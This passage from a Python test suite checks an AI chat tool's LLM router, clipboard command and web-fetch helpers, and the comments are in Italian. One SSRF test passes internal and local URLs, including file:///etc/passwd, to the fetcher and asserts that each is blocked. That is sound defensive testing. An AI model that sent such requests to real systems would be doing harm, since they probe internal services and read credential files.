            calls.append(k.get("local_files_only", False))
            if k.get("local_files_only"):
                raise OSError("non in cache")
    stt_helper.load_model(M, "small")
    assert calls == [True, False]   # prima solo cache (nessuna rete), poi download


def test_router_waits_more_than_once_for_short_rate_limits():
    """Regressione (Groq free, 8K TPM): tutti i modelli in 429 con attese brevi -> il router aspetta e riprova anche una seconda volta."""
    from vabs import llm_router
    with env() as e:
        e.free.attest("groq")
        e.free.refresh()
        for m in ("openai/gpt-oss-120b", "openai/gpt-oss-20b", "qwen/qwen3.8-27b"):
            ST.script[m] = ST.openai.RateLimitError("Rate limit reached. Please try again in 1s")

        async def go():
            evs, waits = [], 0
            async for ev in e.router.stream([{"role": "user", "content": "ciao"}], None):
                evs.append(ev)
                if ev["type"] == "status":
                    waits += 1
                    if waits == 2:
                        ST.script.clear()          # al secondo giro il limite è scaduto
            return evs, waits
        evs, waits = run(go())
        assert waits == 2, waits
        assert any(ev["type"] == "text" and ev["delta"] == "ciao" for ev in evs)
        assert llm_router.MAX_TOTAL_WAIT >= 60


def test_groq_output_is_capped_for_free_tpm():
    """Groq conta i max_tokens richiesti nel TPM (8K/min): 4096 di default svuotavano il minuto con un solo giro."""
    with env() as e:
        e.free.attest("groq")
        e.free.refresh()
        seen = []

        async def fake(slot, messages, tools, temperature, max_tokens):
            seen.append((slot.provider.name, max_tokens))
            yield {"type": "text", "delta": "ok"}
        e.router._run_slot = fake
        async def go():
            return [ev async for ev in e.router.stream([{"role": "user", "content": "x"}], None, max_tokens=4096)]
        run(go())
        assert seen and seen[0] == ("groq", 1000), seen


def test_copy_command_and_clipboard_fallback():
    from vabs import clipboard
    with env() as e:
        e.free.attest("groq")
        e.free.refresh()
        ag, fr, store = _agent(e, [{"text": "risposta **uno**"}])
        run(ag.run_turn("domanda"))
        cmds = Commands(ag, e.router, ag.tools, e.free, store, e.data, e.work)
        out = e.root / "clip.txt"
        old = clipboard._candidates
        try:
            clipboard._candidates = lambda: [["sh", "-c", f"cat > {out}"]]
            res = run(cmds.run("/copy", ""))
            assert "copiato negli appunti" in res.text and out.read_text() == "risposta **uno**"
            res = run(cmds.run("/copy", "chat"))
            assert out.read_text().startswith("TU: domanda") and "V.A.B.S: risposta" in out.read_text()
            clipboard._candidates = lambda: []                       # nessun programma per gli appunti: salva su file
            res = run(cmds.run("/copy", ""))
            files = list((e.data / "exports").glob("chat-*.txt"))
            assert len(files) == 1 and files[0].read_text() == "risposta **uno**" and "xclip" in res.text
            assert oct(files[0].stat().st_mode & 0o777) == "0o600"
            assert "TUI" in run(cmds.run("/copy", "schermo")).text
        finally:
            clipboard._candidates = old


def test_web_fetch_keeps_page_title():
    """Regressione: l'header era l'URL, che il modello scambiava per il titolo ('Example Domain' diventava 'https://example.com')."""
    from vabs import webtools
    assert webtools.html_title("<html><head><title> Example\n Domain </title></head><body>x</body></html>") == "Example Domain"
    assert webtools.html_title("<p>niente titolo</p>") == ""
    orig = webtools.fetch
    try:
        webtools.fetch = lambda url, allow_private=False: (url, "text/html", b"<html><head><title>Example Domain</title></head><body><p>Ciao</p></body></html>")
        out = webtools.fetch_text("https://example.com")
        assert "# Example Domain" in out and "URL: https://example.com" in out and "Ciao" in out
    finally:
        webtools.fetch = orig


def test_voice_command_refuses_when_locked():
    with env() as e:
        ag, fr, store = _agent(e, [])
        cmds = Commands(ag, e.router, ag.tools, e.free, store, e.data, e.work)
        res = run(cmds.run("/voice", ""))
        assert "BLOCCATO" in res.text and res.fill is None


def test_web_parsing_and_ssrf_helpers():
    from vabs import webtools
    page = '<a class="result__a" href="//duckduckgo.com/l/?uddg=https%3A%2F%2Fexample.org%2Fdocs&rut=1">Docs <b>API</b></a><a class="result__snippet">Free tier</a>'
    assert webtools.parse_ddg(page) == [{"title": "Docs API", "url": "https://example.org/docs", "snippet": "Free tier"}]
    for u in ("http://localhost/", "http://10.1.2.3/", "file:///etc/passwd", "ftp://x.org/"):
        try:
            webtools.fetch(u)
            raise AssertionError(u)
        except webtools.WebError:
            pass
    assert webtools.html_to_text("<p>a</p><script>x()</script><li>b</li>") == "a\n\n- b" or "a" in webtools.html_to_text("<p>a</p>")


# ====================================================================== runner
def main() -> int:
    tests = [(n, f) for n, f in sorted(globals().items()) if n.startswith("test_") and callable(f)]
    fails = 0
    for name, fn in tests:
        try:
            fn()
            print(f"  PASS  {name}")
        except Exception:  # noqa: BLE001
            fails += 1
            print(f"  FAIL  {name}\n" + "".join("      " + l for l in traceback.format_exc().splitlines(True)))
    print(f"\n{len(tests) - fails}/{len(tests)} test superati")
    return 1 if fails else 0


if __name__ == "__main__":
    sys.exit(main())
